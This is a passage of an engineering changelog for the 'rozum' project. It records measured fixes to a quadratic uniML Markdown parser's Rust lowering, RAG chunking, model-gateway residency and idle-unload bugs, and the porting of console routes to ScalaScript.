Claimed to build an `SscStr` newtype so JVM UTF-16 code-unit indexing over a Rust UTF-8
`String` would be O(1) instead of O(i). It ended somewhere more useful: **the string
representation was not the main defect**, and six rounds of profiling — each one measuring
rather than reasoning — found six instances of a single, different shape.

Shipped to scalascript `main`, each verified and separately committed:
1. **Self-extend** `xs = xs ++ ys` → `Vec::extend`. This sat in `UniML_parse`'s OWN per-token
   loops (eight sites on `tokens`, `roots`, `diagnostics`), copying the whole accumulated
   vector once per TOKEN. 256 KB parse 61.8 s → 14.4 s on its own. It also exposed a bug in
   the guard both self-mutation rewrites share: `readsName` counted a FIELD spelled like the
   variable (`stepped.batch.diagnostics`) as a read of it, so the rewrite silently refused
   exactly the sites it was written for. `readsNameAsValue` walks only a Select's qualifier.
2. **ASCII fast paths** for five more runtime string helpers — the worst, `_str_substring`,
   materialised a `Vec<u16>` of the ENTIRE string on every call while the line splitter called
   it once per character.
3. **`(s: String).toVector`** — a lowering that could not fire (its receiver test was purely
   syntactic, so a `String` PARAMETER missed it) and would have been wrong if it had (`Vec<char>`
   is code points; `charAt` is code units). Now `encode_utf16()` as `Vec<i64>`. This gives any
   index-based scanner a cheap escape: one hoisted `val chars = text.toVector` pays O(n) once.
4. **Read-only `Vec` captures by reference** — a lifted local def's captured `val` was always
   passed by value, i.e. `.clone()` of a whole vector at every call site.
5. **uniML: scan ref-defs by index**, not by copying the tail. `scanRefDef` already took a start
   index, so `lines.drop(index)` was never needed — and the caller ran the whole expression
   TWICE per line to reach `.get`. O(log n) on the JVM, O(n) here.

**Cumulative: 32 KB 2.768 s → 0.230 s; 256 KB 173.4 s → 13.0 s (~13×).** 504/504
`backendRust/test`, 53/53 uniML markdown tests on the JVM, all four uniML corpora emit and
`cargo build` clean, `v1-jit-size` ratchets bumped with attributed entries.

In rozum: `crates/uniml-md` regenerated onto it, and `MAX_MARKDOWN_TREE_BYTES` raised 16 → 64 KB
— **every** file in `docs/specs` is now chunked syntactically (was 88%), and full coverage costs
16.7 s where partial coverage used to cost 41.5 s. The e2e agrees: 535 s against 571 s before,
covering more. An earlier attempt to raise this same constant was REVERTED on measurement two
days' work ago; the rule that caught it is now recorded next to the constant — against a
quadratic cost, take the figure from the corpus, not from a synthetic benchmark.

**The item stays OPEN, and the diagnosis is the deliverable.** The curve never changed slope
(~3.9× per doubling throughout); each fix only revealed the next instance. What remains is not
a bug but an impedance mismatch: uniML is written in Scala's persistent-immutable idiom, where
append, slice and share are O(1)–O(log n) and copying is not real, while the backend lowers
`Vector` to `Vec`, where each of those is an O(n) copy. Specced as
`ssc-rust-persistent-vector`, whose phase 1 is deliberately a MEASUREMENT (`Vec` vs persistent
RRB vs copy-on-write `Rc<Vec>`) rather than a chosen structure — picking before measuring is
precisely what cost this item its first round. `ssc-rust-string-repr` is demoted with it: real,
but 2.8× of the 13×, and the riskier change (`"String"` is the backend's inference key at 19
sites; a probe produced 27 emitter refusals before a line of Rust compiled).

Two smaller backend gaps were found and recorded: `.isDefined`/`.get` do not resolve on a call
to a lifted local def (its return type never reaches the global table — worked around twice by
promoting the def to a class method), filed as `ssc-rust-lifted-def-return-types`.

## rag-uniml-parser-quadratic — the parser is 2.8× faster, and the hypothesis it was filed on was 11% of the problem
Completed: 2026-08-31

Filed with a suspected cause: ssc→Rust lowering Scala's persistent `Vector` to `Vec<T>` with
eager clones. That was REAL — `xs = xs :+ x` emitted `[&(xs)[..], &[x][..]].concat()`, a
whole-vector copy cloning every accumulated element on EVERY append, O(n) per token and O(n²)
per file, at 96 of the emitted crate's 117 concat sites — and fixing it bought ~11%.

The dominant cost was found by PROFILING instead: the runtime emulates JVM UTF-16 code-unit
indexing over a Rust UTF-8 `String` by walking `encode_utf16()`, so `_str_length` is O(n) and
`_str_code_at` is O(i). A scanner written the ordinary way — `while i < s.length do s.charAt(i)`,
exactly what uniML's `codePointCount` and block scanner do — therefore pays O(n) per iteration in
BOTH, entirely inside the runtime; those two were 40% of the profile. Given an ASCII fast path
(vectorised `is_ascii`, prefix-only, so a mostly-ASCII document with one accented word near the
end keeps it). Both fixes landed in scalascript `main` (`f4e2cd38e`) with a regression test that
asserts the push AND both of its guards; `crates/uniml-md` was regenerated onto them.

Measured, same benchmark: 32 KB 2.768 s → **0.997 s**, 256 KB 173.4 s → **61.8 s** — 2.8× at
every size.

**The speedup was not spent on a wider chunker cap, and that is the part worth remembering.**
Raising `MAX_MARKDOWN_TREE_BYTES` was tried at 64 KB, then 32 KB, and finally measured against
this repo's actual `docs/specs` rather than the synthetic benchmark: 125 files ≤16 KB cost 41.5 s
of parse, while the 15 files in the 16–32 KB band cost 49.5 s on their own. A 32 KB cap therefore
more than doubles reindex parse work for 15 files out of 147 — the whole 2.8× and more, to move
coverage 88% → 98.6%. The synthetic estimate had said "+10–15 s". The cap stays 16 KB, the win is
a 2.8× cheaper reindex at the same coverage, and the numbers now sit next to the constant.

Still O(bytes²) in SHAPE — 2.8× is a constant, and 505 KB `SPRINT.md` merely went ~7 h → ~2.5 h.
Removing the cap outright needs `docs/specs/ssc-rust-string-representation.md`
(`ssc-rust-string-repr`): an `SscStr` newtype carrying a cached ASCII flag, so code-unit indexing
is O(1) per value instead of O(i) per call. Recorded there, with the reason a `(ptr, len)`-keyed
cache must NOT be used (allocation reuse serves the wrong string, and there is no drop hook).
RAG phase 2 — chunking CODE, where files are routinely larger than any doc — stays blocked on it.
146/146 `rozum-agent` lib tests green; scalascript `backendRust/test` 503 → 504; all four uniML
corpora still emit and build clean.

## rag-syntactic-md — syntactic RAG phase 1: uniML chunks the docs, BM25 ranks the sections
Completed: 2026-08-30

Path A landed physically inside rozum: `crates/uniml-md` is uniML's core+markup+markdown compiled
by `ssc-tools emit-rust` and COMMITTED as generated Rust — it builds with plain cargo, so rozum's
own build touches no ssc and no JVM, ever. `scripts/regen-uniml-md.sh` regenerates it from a
scalascript checkout and reproduces the vendored crate byte-identically. The prerequisite for all
of this — every uniML module emitting clean Rust — landed in scalascript `main` the same day
(core 64→0, yaml 184→0, markdown 155→0 real `cargo build` errors).

`rozum_agent::rag_chunk` turns a project into retrievable chunks: `.md` files are parsed into
uniML's lossless tree and cut at top-level heading branches (byte-exact source slices, sections
DISJOINT so a `##` body is never duplicated into its `#` parent's chunk and BM25's document
frequencies stay honest); everything else splits on blank-line runs. `rozum rag index` walks a
project and persists a BM25 index; `rozum rag search` queries it; `search_documents` picks the
persisted index up automatically. Measured on this repo's `docs/specs`: 147 files → 2365 chunks
(~16 per file — sections, not documents), and `rag search "residency admission"` puts the
residency/admission docs in the top 3.

Two uniML findings came out of running it for real, both recorded rather than assumed. **The
parser is O(bytes²)** — 99.2% of chunking cost, ~4× per doubling, tracking bytes and not block
count — so this repo's own 505 KB `SPRINT.md` extrapolates to ~7 hours and an uncapped index would
never finish; mitigated by `MAX_MARKDOWN_TREE_BYTES = 16 KB` (oversized `.md` is still indexed, by
paragraph, and counted in `IndexStats::degraded`), which keeps the syntactic path for 88% of
`docs/specs` and is filed as `rag-uniml-parser-quadratic` — **phase 2 is blocked on it**, since code
files are routinely larger than docs. And `maxBlocks`/`maxLineCodePoints` are ACCEPTED but silently
not enforced, while the other limits halt the parse with a truncated tree and no Error-severity
diagnostic — which is why the fallback triggers on `status != Complete` as well as on diagnostics.
146/146 `rozum-agent` lib tests green (11 in `rag_chunk`), all 8 spec Behavior boxes covered.
Spec: `docs/specs/syntactic-rag.md`.

## participant-model-autodiscover — the resident model is now typed in exactly one place
Completed: 2026-08-28

`com.rozum.gateway`, `com.rozum.assistant`, and `com.rozum.assistant-groups` each carried their own
`--model mlx-community:...` argument — three copies of one fact, and only the first one ever did
anything: a `meetings participant`'s `model` field is purely a label on its outgoing chat request
(logs + the default handle when `--as` is omitted) — the gateway ignores it for routing and always
answers with whatever is actually resident. Operator-reported: raised while asking how to try a 9B
model, having noticed `gateway switch` alone was already enough to change what Telegram answers with.

`meetings participant` / `meetings participant-pool`'s `--model` is now optional. Omitted (the new
default for the two services above), it is asked once from `--gateway-url`'s `/models` at startup —
retried for up to a minute, since a participant is a boot-time daemon that can race the gateway
job's own startup, unlike `rozum launch --gateway-url`'s five-second check (same JSON extraction,
factored into `first_model_display_name`, unit-tested). A future `gateway switch` to a different
model changes what a NEWLY (re)spawned participant announces itself as too, with no plist edit.

`com.rozum.assistant.plist` / `com.rozum.assistant-groups.plist` had their `--model` argument
dropped; `com.rozum.gateway.plist` is now the only place a model spec is written down.
 — a run can now be pointed at the build it means to measure
Completed: 2026-08-16

`rozum launch --gateway-url http://127.0.0.1:PORT` connects to a gateway instead of resolving one
from the registry, which is what "did my change move the matrix?" needs and what `BENCH_GATEWAY_URL`
could never deliver. The named gateway is not managed — no failover respawn, no client lease, no
idle takeover — while the launch-local proxy is kept, because that is where the decode policy is
stamped. Loopback only; the model comes from the target's own `/v1/models`.

`agentic.sh` steers instead of refusing, and the guard it used to need is gone with the
impossibility. Proven the same way the defect was found: a recording proxy in front of the gateway
captured the agent's request, where this morning it captured zero. That capture also settled a
question several entries had been reasoning about — Claude Code sends NO sampling knobs at all.

## ucc-ssc-backend slice 5 — /chat/post, and the port reaches its floor
Completed: 2026-08-16

The last movable route. Fifteen console endpoints now run on ScalaScript behind their existing
gates and the door; everything still in Rust is there for a stated reason — process-global state,
or a primitive no backend offers (detached spawn, a stdin pipe).

`ROZUM_MEETING_REST` was added so the route could be ACCEPTED: its upstream was hardcoded in both
implementations, so comparing them meant posting real messages into the operator's rooms. Compared
against two recording upstreams instead — 5 identical responses, 3 identical forwards, and the
upstream-failure path matching too.

## ucc-ssc-plist-in-repo — the setting that turns the switch on lived on one disk
Completed: 2026-08-16

`ROZUM_UCC_SSC_ORIGIN` routes nine console endpoints to the ScalaScript server, and it existed only
in the installed plist — not in the template beside it in this repo. Rebuilding the machine from
the checkout would have quietly served all nine from Rust, because falling back is the safe
behaviour and therefore a silent one. Five job definitions are now carried in the repo (four had no
copy at all), byte-identical to what launchd obeys.

`doctor --services` gained `svc:plists`: it compares each declared service's installed plist with
the repo's copy, names the keys that differ, and skips when not run from a checkout rather than
guessing.

## ucc-ssc-backend slice 4 — nine action routes on ScalaScript, and one that must never move
Completed: 2026-08-16

`/control/project/add` and eight of nine `messenger/*` are served by the `.ssc` program behind their
existing gates. The console's proxy had to learn the method and the body first: it issued a GET
whatever it was given, so a ported POST would have become a silent read of the same path.

`messenger/bot/add` stays Rust as a rule, not a backlog item — it passes the bot token to the child
on stdin so it never reaches an argv, and the toolkit's `exec` has no stdin.

Accepted the way a mutating route has to be: both implementations in isolated `HOME`s, the Rust half
as a second console with its own admin fixture, comparing responses AND the files each wrote — 14
requests byte-identical, registries byte-identical with Cyrillic values intact. The operator's
registries, bots and launchd jobs were never in the experiment.

## ucc-ssc-backend slice 3 — three read routes on ScalaScript, and what the acceptance caught
Completed: 2026-08-16

Nineteen read routes was the census; eight are in the `read` permission group and three of those
can move at all — the rest read state that lives inside the gateway process. `/chat/messages`,
`/chat/incidents` and `/control/matrix/cell` are now served by the `.ssc` program behind the same
`require_perm_read` gate and the door, with the authenticated cell sharing one body with its public
twin.

Compared against the Rust handlers **side by side on live data** rather than against the previous
deploy: chat 22/22 and cell 1983/1983 byte-identical. That comparison is what caught slice 1
shipping a difference — `task_info` fifth instead of second, and its own keys sorted instead of in
file order — which yesterday's self-comparison could not see. Fixed for both routes.

Cost: three SILENT ScalaScript rust-lane divergences, each found by building a probe that ran the
same source on both lanes. A JSON array also matches a `Map` type pattern, so arm order decides the
answer; `take(n)` after `map` returns empty; and `jsonParse` panics on bad input, after which the
http runtime's poisoned mutex leaves the server answering nothing at all. Filed in BACKLOG, the
last one first.

## ucc-ssc — the door is closed, and the check that watches it means something again
Completed: 2026-08-16

Slice 2 left the door built and open. Closed now: one secret in `rozum_core::door`, read
env-then-file by all three processes that must agree on it, and the `.ssc` server refuses anything
that did not come through the console.

Accepted against a reference that could not move — 1975 cells captured from the live console
first, then **1975 of 1975 byte-identical** through the closed door. That also settled the
toolchain-vintage question empirically rather than by rebuilding the operator's shared tree. A
first pass read 1971/1975; re-querying showed four dropped connections, so the sweep was repeated
with a retry and came back clean.

Two things the doing found that the writing had not. A request through the console passed the
closed door, which read as a bypass until instrumenting the door showed the header arriving — a
sibling's deploy had already published the Rust half, and `strings` said otherwise because the
console runs `~/.cargo/bin/rozum-gateway`, not the path I checked. And carrying the secret in
`doctor` was not enough: a door refusal and a token refusal are both 403, so the probe now reads
the body and reports secret drift by name instead of a green that proves less than it looks like.

## ucc-ssc-backend slice 2 — the session question, answered by measurement
Completed: 2026-08-16

The question that blocked every remaining route: how does a `.ssc` server participate in a session
it does not own? Answered by counting rather than arguing — `require_auth` injects the user id and
no route handler reads it (`grep -c Extension control.rs` → 0), so the gate stays in Rust and the
ported server needs no principal at all. Re-implementing the session chain would have duplicated a
security decision whose result the ported code never sees.

What that arrangement actually needs is a door: `:8412` is reachable by every local process, and
the toolkit binds TCP only. One shared secret, resolved env-then-file like `ROZUM_WEB_SECRET`; the
`.ssc` half fails closed, the proxy deliberately does not. Built and NOT yet closed — the deployed
binary predates it — with the three steps to close it, and slice 3 blocked until they are done.

## meeting-socket-ownership — accepted on the host, and one thing the acceptance found
Completed: 2026-08-16

Taken as an open item because `BUGS.md` said the ownership half was still open. It was not: the
lock, the refusal and five unit tests were already in the tree, and the stale sentence lived in a
`Previously:` paragraph whose tense nobody updated. Re-read the code first, per the standing
lesson, so what actually happened here is an ACCEPTANCE — the spec's host verification, which had
never been run against the wedged case.

It found a real defect. A challenger refused by the lock printed the right paragraph and exited 0,
telling every `$?` reader that the daemon had started; it exits 1 now, while "already running"
keeps 0 because then the service does exist. Both measured on an isolated `XDG_RUNTIME_DIR`, so the
operator's daemon was never in the experiment.

## residency-release-on-unload — the freed RAM stayed reserved, so nobody could use it (BUG-053)
Completed: 2026-08-16

BUG-052's fix finally made idle-unload reachable, and the ledger showed what happened next: the
model's ~7.4 GiB went back to the host and the reservation did not. `/stats` reported
`loaded: false` with `mlx_memory_mb.active: 0` while `residents/82685` still claimed 7 892 971 128
bytes. Any sibling gateway asking for that memory waited out its 240 s and refused, against a
machine that had it free. Freeing memory that no one may then allocate is not freeing it.

The reservation belonged to the PROCESS: `acquire_residency`'s guard is bound to `_residency` in
`main.rs` for the daemon's lifetime, and `Switchboard::unload` dropped the backend and nothing else.
From the other direction every republish path derived the primary's footprint from its model ID, a
question that has the same answer loaded or not — so no path in the code could publish "loaded: no".

Fixed in two halves that are only correct together. `residency_to_publish` counts the primary while
`backend.is_some()`, which is what makes the freed RAM allocatable by anyone else; and
`share::readmit_my_reservation` asks again on the way back up, deciding and republishing under the
admit lock, with the lazy reload building nothing until it says yes. Whatever we give back a sibling
may take — lowering without re-admitting is a plain overcommit hole, BUG-003's cascade reached from
the far side. Both regression tests were checked to fail against the old code.

Self-caught the same day: that re-admit first ran through the full `admits`, free-RAM lever
included, and twenty minutes after deploy every chat request answered 503 on a host that had the
room — the footprint is a padded startup estimate, 7527 MB against 2893 MB of MLX active memory.
Fitting a load to the host is `adapt_n_ctx_to_fit`'s job upstream, where it already happens; the gate
now asks only what the release opened — the ledger, plus kernel pressure.

Shipped with it: the idle-unload default drops to 300 s. Reload measured end-to-end at 1.1–3.6 s
with the weights in the page cache and 15–23 s once builds had churned it, against ~7.4 GiB held on
a 36 GiB host. The durable plist stops pinning `ROZUM_GATEWAY_UNLOAD_IDLE_SECS` altogether — it said
1200 while the code said 900, and only the plist decided anything.

Verified live across a full cycle: idle → `loaded: false`, `active: 0`, ledger 0 → next request
reloads, answers, and republishes 7 892 971 128.

## idle-exit-beats-unload — the durable gateway reloaded its model every 15 minutes (BUG-052)
Completed: 2026-08-16

Idle-exit defaults to 900 s and idle-unload is 1200, so the smaller always won and the unload branch
was dead code. The process exited, KeepAlive returned it within seconds, and it eagerly reloaded the
weights — no RAM freed for any useful time, a full load paid every quarter hour.

Surfaced by BUG-051 rather than caused by it: while the doctor's probe reset the idle clock every
300 s neither threshold could be reached, so the ordering was wrong but invisible. The same log line
proves both — `gateway_exit {reason: idle, idle_secs: 900}` is the first time that clock ever
reached 900.

A gateway that can reload now does not idle-exit at all. "Later" would only lengthen the cycle;
unload is strictly better for it in every case. Idle-exit remains where it is the only lever — no
builder, or unload switched off, which is what the bench harness sets so its per-run gateways still
go away.

## resident-model-upgrade — Qwen3.5-9B measured against the resident 4B, and rejected
Completed: 2026-08-15

Same 24 cells, same conditions, same day: **24/24 for both**. The 9B costs 1.84× the wall time
(30 min vs 16) and has a tail the 4B does not (12–262 s per cell against 6–71). No task was found
where it is better, so the 4B stays. Getting there needed a loader fix — `Qwen3.5-9B` states
`tie_word_embeddings` only at the wrapper level, which the fork required inside `text_config`
(BUG in the fork, pinned as `d15537e`).

**Three attempts at a task that separates them, all three missed for one reason: difficulty was set
by the shape of the task, not by what the models lack.** `leapday` (defect two calls below the
failing test, no signpost) went 3/3 on the 4B — the Gregorian rule is known, only its application
was hidden. `board` (four interacting rules, nothing to recall) went 0/3 on BOTH, with two repair
rounds and 314–637 s per cell.

The evidence names the real ceiling: the 4B dies on `expected &str, found String`, the 9B on
`cannot borrow as mutable because it is also borrowed as immutable`. Neither reaches the rules. On
this stack the wall is Rust's type and borrow system, so any from-scratch task hits it first and
hides the difference. The next attempt needs a COMPILING skeleton where the change is to logic
rather than to ownership — the shape of `debug`, with the difficulty in the logic and no signpost.

Both tasks are committed rather than discarded: `leapday` is a fair ninth task, `board` is currently
unpassable and stays out of the default list.

## idle-unload-never-fires — the health check was holding the model (BUG-051)
Completed: 2026-08-15

`services.rs` probes the gateway with `GET /v1/models`, the activity middleware bumped `last_active`
on every request whatever the path, and `com.rozum.doctor` runs that probe every 300 s against a
1200 s unload threshold. The idle timer was reset four times before it could expire, so the
idle-unload was not disabled or misconfigured — it was unreachable.

Found while waiting for the model slot to free for a benchmark: 93 minutes after the last client
request the model was still resident, lease directory empty, no connections, 7.89 GiB reserved,
`ROZUM_GATEWAY_UNLOAD_IDLE_SECS=1200` correct in the running process, and `rozum doctor` reporting
`7 ok, 0 warn`.

`last_active` now means USE. Deny-list rather than allow-list, because a missed probe leaves the
model resident (today's behaviour) while a missed inference path would unload it under a live
client. Two tests, one per direction. Not yet deployed: the running gateway is the installed binary.

Also worth keeping: `ps` reports this gateway at RSS 0.03 GB with a model loaded, because MLX holds
weights outside the process heap. The real numbers are `/stats` `mlx_memory_mb` and the ledger's
`footprint_bytes`.

## determinism-through-the-launch-proxy — the matrix's greedy decode reaches a borrowed gateway again
Completed: 2026-08-15

`ROZUM_FORCE_GREEDY` / `ROZUM_SAMPLING_SEED` are read from the environment of the process serving
the model, so they stopped applying the day the bench began borrowing a resident gateway
(2026-08-07): `run_full_matrix.sh` exported greedy, `agentic.sh` passed it down, and the launchd
daemon actually decoding never saw it. Eight days of cells were sampled at the client's temperature
under a launcher that said greedy — which is how `rpn`, green 11 of 11, came back red on one sample.

The policy now travels on the request (`x-rozum-decode` / `x-rozum-seed`): `rozum launch`'s proxy
stamps it, the gateway honours it per-request, and a gateway someone else is using is never
touched. Absent headers are byte-identical — `wire-golden.txt` gained eight lines and changed none.
`request_start` now logs the EFFECTIVE decode, so the eight-day gap could not repeat unseen, and
each bench cell gets its own seed so REPS still measures a rate over independent draws.

Verified live end to end: same body, one header, `decode='sampled'` → `decode='greedy' seed=1234`;
and an agent launched with `ROZUM_FORCE_GREEDY=1 ROZUM_SAMPLING_SEED=4242` produced a gateway
request logged `greedy seed=4242` through the proxy.

## bench-keeps-evidence-on-a-red — a failed cell is now reopenable
Completed: 2026-08-15

The harness deleted every cell's workdir a second after writing its CSV row, so a red left no
program, no transcript and no verify output; `results/runs/` stayed empty while the footer
promised per-run logs. Twice that turned a measurement into an inference — most recently an `rpn`
cell that printed 20 for `3 4 + 5 *`, where the program could no longer be read. Failed cells now
copy themselves into the results directory (32 KB each, `target/` excluded), reps land side by
side, and the footer says which of the two it is.

## bench-gateway-url-unreachable — a run may no longer name a gateway it did not use
Completed: 2026-08-15

`BENCH_GATEWAY_URL` steered the harness and nothing else: agents take their base URL from
`rozum launch`, which reuses whatever the active-gateway registry names. Caught with a recording
proxy while chasing an `rpn` red — the run announced :8199, the proxy logged zero bodies, the cell
ran on :8089, and no line of the output said so. The harness now resolves the gateway the agent
will actually use and refuses the run when it differs, when nothing is registered (launch would
spawn a second copy of the weights), or when the URL has no port to compare.
`scripts/bench/test-agentic-gateway-url.sh` covers all six branches in CI in a second.

## windows-tmux-bash-refusal — say it at the door, not four layers down
Completed: 2026-08-15

Terminal sessions drive `tmux` and the matrix drives a thousand lines of bash. Neither exists on
Windows and neither is a platform arm — one is ConPTY plus a session manager written from scratch,
the other is porting a harness. Both used to fail as the OS's own "program not found" from inside
`Command::new`, after a registry entry or a queued job, a result directory and a `running` status row
already existed. Now each route answers 501 naming the missing tool and what replacing it would take,
before anything is created.

Verified the `#[cfg(windows)]` bodies are actually compiled — the trap in writing them on a Mac: a
deliberate undefined name inside made the cross-check fail, removing it returned it to 0.

Closes `windows-tmux-bash-refusal`, and with it the last open line of `windows-portability` besides
the engine work tracked elsewhere.

## anthropic-thinking — the last line of the wire sweep, and the entry named the wrong field
Completed: 2026-08-15

Claude Code sends `thinking` as `{"type":"disabled"}` / `{"type":"adaptive"}` — a switch, not the
`{type: enabled, budget_tokens}` budget the entry assumed. Declared and read, deliberately not
mapped: `reasoning_effort` is a level with no "off", and `None` makes the template apply `medium`,
the opposite of `disabled`.

The capture found more than it went looking for. Every request carries `output_config` with
`{"effort": …}` and `{"format": {"type":"json_schema", …}}`, so structured output existed on a third
dialect and was dropped — BUG-034's shape one dialect on — while the code comment asserted the
Messages API "genuinely does not define" it. Both halves reuse the existing parsers.

`xhigh` is the part only a real capture shows: the shared validator accepts `low|medium|high`, so a
client asking for MORE thinking parsed to `None` and the template applied `medium`. Clamped to
`high`. Four tests; golden wire files untouched.

## responses-previous-id — measured instead of wired: codex does not send it
Completed: 2026-08-15

The last open line of `wire-parameter-coverage`, and the entry was explicit that the claim was
unverified: if codex sends `previous_response_id`, ignoring it drops conversation state rather than
a knob. It does not send it — not on the first turn, not on a continuation. It sends `store: false`
and resends the whole conversation in `input` (3 items, then 5 after a tool call). Nothing is
dropped, and wiring the field would be speculative code for a client that explicitly asks us to keep
no state.

Measured with a 30-line fake `/v1/responses` that logs each body and returns a `function_call` first,
so codex had to take a second turn — a continuation being the only place the field could appear.
`strings` on the codex binary was not enough and would have pointed the wrong way: the name is in
there six times, all in trace-replay code and prompt text.

The census that fell out: codex sends 12 top-level fields, `/v1/responses` declares 9. The three
dropped are an installation id, an empty `include`, and `prompt_cache_key` — the last one is the
only interesting one, and it is still not worth wiring while `session_id` is `None` at all three
producers and MLX prefix reuse keys on token ids.

## ucc-ssc-deploy — slice 1 in production, and the check that caught it not being
Completed: 2026-08-15

The live console serves `/control/public/matrix/cell` and `/view/{token}` from ScalaScript:
`com.rozum.ucc-ssc` on loopback, `ROZUM_UCC_SSC_ORIGIN` on the console job.

The first attempt LOOKED perfect and was not switched at all. `launchctl kickstart -k` restarts the
process from the job definition already loaded, so the new environment entry never reached it; all
371 sampled answers matched, because the Rust handler was still producing them. Stopping the .ssc
and seeing `:8411` answer 200 instead of 502 is what found it — the switch refusing to fall back is
the only reason this was not deployed believing itself live.

Also lands the rebuild path this needed before it could be a service at all: a build script and an
`install-bins.sh` arm. A deployed binary nobody can rebuild is BUG-030, which cost a week.

## openai-client-stream-usage — BUG-033's client half: we parsed the token counts and never asked for them
Completed: 2026-08-15

`openai_http.rs` pinned, with a test, that a streamed chunk carries `usage` — and never sent
`stream_options: {"include_usage": true}`, which is what OpenAI requires before it will. Against a
spec-compliant upstream every `Done` reported 0 tokens in and 0 out: no error, a number that looks
like a measurement.

Deferred once because it changes an OUTBOUND request to servers that cannot be probed from here. The
answer was neither a probe nor an operator flag: ask, and fall back on the one refusal that means "I
do not know this field", remembered per endpoint so only the first request pays. Name-based, because
retrying any 4xx would hide the real reason behind the second failure. `ROZUM_OPENAI_STREAM_USAGE=0`
for a refusal shape the code does not recognise.

Four tests, no network. What cannot be proven here — a real third-party server's behaviour — is what
the fallback exists for.

## matrix-capability-rate — the headline counted cells that never measured the model
Completed: 2026-08-15

`NON_CAPABILITY_RC = {1, 2}` and a docstring promising those are "EXCLUDED from every rate" were
already in `summarize_matrix.py`; `rate()` counted every row anyway, so the constant only decided
whether a whole model was called broken and never removed a bad cell from a healthy one.

Found by making the mistake on this repository's own data: reading `per-run.csv` by the `pass`
column put the resident model at 73/88 with `fix` at 10/18 and produced the conclusion "weak at
editing code". It is **51/52**. Fourteen of the fifteen failures were an agent error, an infra crash
or a timeout, most against a model build deleted a month earlier; the one real miss is a single
`wordcount` rep in a run archived as BUG-014 evidence, where the same agent passed the same task on
another rep.

The rate now applies the constant, and the headline always prints what it dropped — including zero,
because an exclusion nobody can see is the same trap one line on. Passing cells are never excluded
whatever their rc (13 of 105 rows in one historical file are `pass=1, rc=1` from before the codes
existed; historical output verified unchanged), and delivery failures rc 11/12/13 stay in the
denominator because they are a property of the model with its driver.

Mirrored in the byte-identical `.ssc` twin, parity re-confirmed. `test-summarize-matrix.sh` in CI:
9/9, and 6/9 with exit 1 when the fix is reverted.

## ucc-ssc-public — slice 1 of the .ssc console port, finished, and the six upstream defects it cost
Completed: 2026-08-15

`/control/public/matrix/cell` and `/view/{token}` served from ScalaScript, equal to the Rust
handlers they replace on **1892/1892 cells** in status and every field, and byte-identical on
`/view` for a live, a bogus and an empty token. It builds and runs on scalascript's **unmodified
main**: every workaround is out and nothing upstream is outstanding.

Six defects had to be fixed there to get here, none of them known when the slice was written — the
route handler lowered to `-> String`, a query value delivered raw, `indexOf` on a String, a
three-operand concatenation, `length` counting bytes while `substring` counted characters (a panic
mid-request that poisoned the server), and no way to keep `serve` off the LAN. Each was found by
porting a route, minimised, filed with both lanes measured, and re-measured here before its
workaround came out.

One of their fixes broke this file rather than helping it: closing `toint-on-a-non-integer-diverges`
by making both lanes abort turned `isInt`'s round-trip into a landmine — `isNumeric` runs on every
CSV field and `seconds` is `3.1`. It BUILT and would have died on the first request. `isInt` is a
digit walk now, permanently: `toInt` is partial and this predicate must be total.

Nothing live is switched. `ROZUM_UCC_SSC_ORIGIN` unset is today's behaviour exactly and an
unreachable origin answers 502 rather than falling back; `SSC_HTTP_BIND=127.0.0.1` keeps the .ssc
server on loopback — demonstrated, with the host's own LAN address refusing. Installing the binary,
setting the variable and supervising the process remain the operator's.

## plugin-wireprotocol — one spine behind three wire dialects, on an operator override of a decision that was two-thirds right
Completed: 2026-08-14

`architecture-spi.md` investigated a `WireProtocol` trait in Stage 3, rejected it, and wrote down
why. The operator overrode that. Re-measuring first says the rejection was **two-thirds right**, and
both live thirds are honoured here: each dialect keeps its own typed extractor, so axum validates
exactly what it validated before, and each keeps its own SSE sequence, so no dialect is bent into
another's shape. Nothing about parse or serialize was abstracted.

What the earlier investigation did not weigh is what sits *between* them: acquire the model lease,
fit the prompt to the context window, attach the elision note, estimate tokens, build the
`ChatRequest`, run the loop-breaker, meter, apply the generation timeout, branch on `stream`. About
45 lines, written three times, on the path every agent and the whole matrix runs through — and every
cross-cutting change to it had to be made three times or be wrong in one place.

It had already drifted, which is the argument in one line: `/v1/messages` builds its sampling from
`temperature` and `max_tokens` alone, because `AnthropicReq` declares no `top_p` and no `top_k` —
both defined by Anthropic's own Messages API. A client that sends them has them silently dropped.
Left unfixed on purpose (this change is behaviour-preserving by construction) and now visible as
data in the golden file instead of as an absence in one of three handlers.

**The cost, stated plainly: +249/−205 lines of code — the seam is 44 lines LARGER than what it
replaced.** It does not shrink the file. What it buys is that the spine exists once and cannot drift
again, and that the next cross-cutting change is one edit instead of three. Stage 3 priced the
indirection correctly; it only missed what was being triplicated.

The gate is the part worth copying: `crates/rozum-gateway/src/testdata/wire-golden.txt`, frozen in
its own commit **before** any handler was touched and byte-identical after. Six cases — three
dialects × streaming/not — each recording the exact response bytes AND the request that reached the
backend (roles, text, tool names, every sampling knob), because a mis-moved field is invisible in
the response and would otherwise ship.

Not proven: the agentic matrix has not been re-run against it. The gate is hermetic — it covers the
mapping and the bytes, not a real model under a real agent. Specs: `docs/specs/wire-dialect-seam.md`.

## windows-service-install — Windows was not missing a service arm, it was taking the wrong one
Completed: 2026-08-14

`rozum service install` and `rozum meetings install` split on `macos` / `not(macos)`, so Windows
generated a **systemd** unit into `%APPDATA%`, wrote it, and then failed to spawn `systemctl`. It
compiled and Windows CI was green — the wrongness was entirely in what it did.

Task Scheduler and not `sc.exe`: both existing arms install a per-user thing, `sc.exe` installs a
machine service under `LocalSystem`, and the SCM kills any binary that does not speak the service
control protocol — an SCM entry point in the BINARY, not an arm in a file generator. What `sc.exe`
would buy is written down instead of dismissed: a task only runs while someone is logged on.

Two files, because task XML has no element for environment variables and all three services pass
one; the generated `.cmd` sets them and appends both streams to the log the plist names. A double
quote is refused rather than escaped — `cmd.exe` has no total escape and the failure mode is a
service silently started with different arguments.

Proven the cross-check compiles the arm rather than skipping it, by making it fail on purpose
(E0425 on Windows, 0 on macOS). 14 generator tests, workspace `--lib` green. Nothing has run on
Windows; the spec says which half is a claim. Also answers the question `windows-spawn-seams` handed
over — tmux/bash get a refusal, filed as `windows-tmux-bash-refusal` with the reasoning.

## extract-shared-serving-helpers — closed by measurement, and the one real item was a divergence in the number the residency gate trusts
Completed: 2026-08-14

The entry listed four things still to lift into the shared serving layer. **Three of them no longer
existed** — and finding that out cost less than doing them would have.

*UTF-8-safe incremental detokenize* and *multi-EOS stop* are already in
`rozum_core::engine::consume_tokens`, lifted there by the `native-engine-spi` A2a work: it streams
